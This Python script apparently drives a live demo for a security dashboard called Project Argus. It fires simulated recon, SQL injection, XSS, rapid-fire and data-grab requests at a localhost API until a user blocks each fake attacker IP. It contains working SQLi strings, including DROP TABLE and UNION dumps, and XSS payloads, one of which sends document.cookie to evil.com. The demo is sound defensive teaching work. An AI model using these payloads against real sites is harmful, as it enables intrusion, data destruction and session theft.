"""
demo_loop.py  —  Project Argus Live Demo Attack Loop

BLOCKING IS LIVE:
  - Syncs blocked IPs from the API every 2 seconds (background thread)
  - Checks before EVERY single request — if blocked, stops immediately
  - Blocked IPs are removed from the attacker pool permanently
  - Block all 10 IPs to fully stop the simulation
"""
import sys, time, random, threading
import requests as http

BASE_URL = "http://localhost:8000"

ATTACKER_IPS = [
    "185.220.101.47",
    "45.142.212.100",
    "31.184.198.23",
    "194.165.16.5",
    "91.108.4.100",
    "103.21.244.0",
    "5.188.210.33",
    "77.247.110.149",
    "198.98.56.144",
    "162.247.74.200",
]

ATTACKER_NAMES = [
    "Black Hat 👾",    "l33t H4x0r 💀",   "APT-Simulator 🔥",
    "Script Kiddie 😈","Dark Phantom 🕶",  "Zero Root 🦾",
    "Ghost Viper 🐍",  "Null Byte 💣",     "Shadow Wolf 🌑",
    "Iron Cobra 🔩",
]

HEADERS = {"Content-Type": "application/json"}

# ── Shared blocked-IP state ────────────────────────────────────────────────────
_blocked: set  = set()
_pool:    list = list(ATTACKER_IPS)
_lock = threading.Lock()

def _sync():
    global _blocked, _pool
    try:
        r = http.get(f"{BASE_URL}/monitor/state", timeout=2)
        if r.ok:
            fresh = set(r.json().get("blocked_ips", []))
            with _lock:
                newly = fresh - _blocked
                _blocked = fresh
                for ip in newly:
                    if ip in _pool:
                        _pool.remove(ip)
            return newly
    except Exception:
        pass
    return set()

def _sync_loop():
    while True:
        _sync()
        time.sleep(2)

def blocked(ip):
    with _lock:
        return ip in _blocked

# ── HTTP helpers ───────────────────────────────────────────────────────────────
def _hdr(ip, ua="python-requests/2.31.0"):
    return {**HEADERS, "X-Simulated-IP": ip, "User-Agent": ua}

def GET(path, ip, ua="python-requests/2.31.0"):
    if blocked(ip): return "BLOCKED", True
    try:
        r = http.get(f"{BASE_URL}{path}", headers=_hdr(ip, ua), timeout=4)
        if r.status_code == 404:
            n = _sync()
            if ip in n or blocked(ip): return "BLOCKED", True
        return r.status_code, False
    except Exception as e:
        return f"ERR", False

def POST(path, body, ip, ua="python-requests/2.31.0"):
    if blocked(ip): return "BLOCKED", True
    try:
        r = http.post(f"{BASE_URL}{path}", json=body, headers=_hdr(ip, ua), timeout=4)
        if r.status_code == 404:
            n = _sync()
            if ip in n or blocked(ip): return "BLOCKED", True
        return r.status_code, False
    except Exception as e:
        return f"ERR", False

# ── Display helpers ────────────────────────────────────────────────────────────
def banner(text, char="="):
    w = 56
    print(f"\n{char*w}\n  {text}\n{char*w}")

def log(name, action, path, st, note=""):
    s = str(st)
    sym = "🚫" if s=="BLOCKED" else ("✅" if s[:1]=="2" else ("⚠ " if s[:1]=="4" else "🔴"))
    print(f"  {name:<22} {action:<10} {path:<32} [{sym} {st}]{'  → '+note if note else ''}")

def pause(a=0.3, b=0.9): time.sleep(random.uniform(a, b))

# ── Attack modules — each returns False if IP was blocked mid-attack ──────────
def do_recon(ip, name):
    banner(f"RECON — {name}  [{ip}]", "-")
    ua = random.choice(["GoBuster/3.6","dirbuster/1.0","python-requests/2.31.0"])
    for p in ["/robots.txt","/.env","/.git/config","/admin","/wp-admin","/phpmyadmin",
              "/internal-admin","/config","/backup","/api/v1/users","/server-status",
              "/console","/actuator/health","/debug","/shell"]:
        st, blk = GET(p, ip, ua)
        log(name, "PROBE", p, st, "DATA!" if str(st)=="200" else "")
        if blk: return False
        pause(0.15, 0.5)
    return True

def do_sql(ip, name):
    banner(f"SQL INJECTION — {name}  [{ip}]", "-")
    payloads = [
        ("OR bypass",        {"username":"admin' OR '1'='1","password":"x"}),
        ("Comment bypass",   {"username":"admin'--","password":"x"}),
        ("Stacked query",    {"username":"admin'; DROP TABLE users;--","password":"x"}),
        ("UNION dump",       {"username":"' UNION SELECT username,password,NULL FROM users--","password":"x"}),
        ("Time-based blind", {"username":"admin' AND SLEEP(5)--","password":"x"}),
        ("Double-quote",     {"username":'admin" OR 1=1--',"password":"x"}),
    ]
    for label, body in payloads:
        st, blk = POST("/api/auth/login", body, ip, "sqlmap/1.7.8")
        log(name, "SQLi", "/api/auth/login", st, label)
        if blk: return False
        pause(0.2, 0.7)
    return True

def do_xss(ip, name):
    banner(f"XSS — {name}  [{ip}]", "-")
    for pl in ['<script>alert("xss")</script>','"><img src=x onerror=alert(1)>',
               "javascript:alert(document.cookie)",'<svg onload=alert(1)>',
               '"><script>fetch("http://evil.com?c="+document.cookie)</script>']:
        st, blk = POST("/api/search", {"q": pl}, ip, "Mozilla/5.0")
        log(name, "XSS", "/api/search", st, pl[:40])
        if blk: return False
        pause(0.2, 0.6)
    return True

def do_rapid(ip, name):
    banner(f"RAPID-FIRE — {name}  [{ip}]", "-")
    targets = ["/api/users","/api/admin/dashboard","/admin","/api/db/dump"]
    for i in range(20):
        if blocked(ip):
            print(f"\n  🚫  {name} BLOCKED mid-burst at req #{i+1}!\n")
            return False
        p = random.choice(targets)
        st, blk = GET(p, ip)
        if i % 5 == 0: log(name, f"BURST#{i+1}", p, st)
        if blk: return False
        pause(0.05, 0.15)
    print("  Burst complete.")
    return True

def do_exfil(ip, name):
    banner(f"DATA EXFIL — {name}  [{ip}]", "-")
    for method, path, body in [
        ("GET","/api/db/dump",None),("GET","/api/users",None),
        ("GET","/.env",None),("GET","/backup",None),
        ("GET","/api/admin/dashboard",None),
        ("POST","/api/auth/login",{"username":"admin","password":"argus_demo"}),
    ]:
        st, blk = (GET(path,ip,"curl/7.88.1") if method=="GET"
                   else POST(path,body,ip,"curl/7.88.1"))
        log(name, "EXFIL", path, st)
        if blk: return False
        pause(0.3, 0.8)
    return True

def do_scanner(ip, name):
    banner(f"SCANNER — {name}  [{ip}]", "-")
    for p in ["/phpmyadmin","/wp-admin","/wp-login.php","/server-status",
              "/.htaccess","/cgi-bin/","/manager/html","/jmx-console"]:
        st, blk = GET(p, ip, "Nikto/2.1.6")
        log(name, "SCAN", p, st)
        if blk: return False
        pause(0.2, 0.5)
    return True

# ── Sequences ──────────────────────────────────────────────────────────────────
SEQUENCES = [
    ["recon","sql","rapid"],   ["sql","xss","exfil"],
    ["recon","rapid","xss","sql"], ["scanner","sql","exfil"],
    ["rapid","recon","sql","xss","exfil"], ["scanner","rapid","sql"],
    ["xss","recon","exfil"],
]
FN = {"recon":do_recon,"sql":do_sql,"xss":do_xss,
      "rapid":do_rapid,"exfil":do_exfil,"scanner":do_scanner}

# ── Startup ────────────────────────────────────────────────────────────────────
def wait_for_api():
    print(f"\n  Waiting for API at {BASE_URL}", end="", flush=True)
    for _ in range(90):
        try:
            http.get(f"{BASE_URL}/", timeout=2)
            print("  ✅ ONLINE\n")
            return True
        except Exception:
            print(".", end="", flush=True)
            time.sleep(1)
    print("\n\n  ❌ API not reachable.\n")
    return False

# ── Main ───────────────────────────────────────────────────────────────────────
def main():
    print("\n" + "="*56)
    print("  PROJECT ARGUS — LIVE ATTACK DEMO")
    print(f"  Target   : {BASE_URL}")
    print(f"  Dashboard: {BASE_URL}/dashboard")
    print()
    print("  ⚡ BLOCKING IS LIVE — How it works:")
    print("  • Block an IP on the dashboard")
    print("  • That attacker stops IMMEDIATELY mid-attack")
    print("  • They can never attack again this session")
    print("  • Block all 10 IPs = you win")
    print("="*56)

    if not wait_for_api():
        input("Press Enter to exit...")
        sys.exit(1)

    _sync()
    threading.Thread(target=_sync_loop, daemon=True).start()

    round_num = 0
    seqs = SEQUENCES.copy()
    random.shuffle(seqs)

    try:
        while True:
            with _lock:
                available = [ip for ip in _pool if ip not in _blocked]

            if not available:
                banner("🏆  ALL ATTACKERS BLOCKED — YOU WIN!  🏆", "★")
                print("  Every attacker IP has been blocked.")
                print("  Zero real data was ever exposed.\n")
                print("  Press Ctrl+C or close this window.")
                while True: time.sleep(5)

            round_num += 1
            seq  = seqs[(round_num-1) % len(seqs)]
            ip   = random.choice(available)
            idx  = ATTACKER_IPS.index(ip) if ip in ATTACKER_IPS else 0
            name = ATTACKER_NAMES[idx % len(ATTACKER_NAMES)]

            with _lock:
                blk_count = len(_blocked)

            banner(f"ROUND {round_num}  ·  {' → '.join(s.upper() for s in seq)}", "═")
            print(f"  Attacker : {name}")
            print(f"  IP       : {ip}")
            print(f"  Status   : {blk_count}/10 blocked  |  "
                  f"{len(available)}/10 active\n")

            halted = False
            for key in seq:
                if blocked(ip):
                    print(f"\n  🚫  {name} ({ip}) blocked before {key.upper()} phase.\n")
                    halted = True
                    break
                ok = FN[key](ip, name)
                if not ok:
                    halted = True
                    break
                time.sleep(random.uniform(0.5, 1.5))

            with _lock:
                blk_count = len(_blocked)
            cooldown = 4 if halted else random.randint(8, 16)
            banner(
                f"ROUND {round_num} {'⛔ HALTED' if halted else '✅ COMPLETE'}  ·  "
                f"Blocked: {blk_count}/10  ·  Next in {cooldown}s", "─"
            )

            for i in range(cooldown, 0, -1):
                with _lock:
                    bc = len(_blocked)
                print(f"\r  Next round in {i}s  |  "
                      f"{bc}/10 IPs blocked  |  "
                      f"Use dashboard to block attackers...      ",
                      end="", flush=True)
                time.sleep(1)
            print()

    except KeyboardInterrupt:
        print("\n\n  Attack loop stopped.\n")

if __name__ == "__main__":
    main()
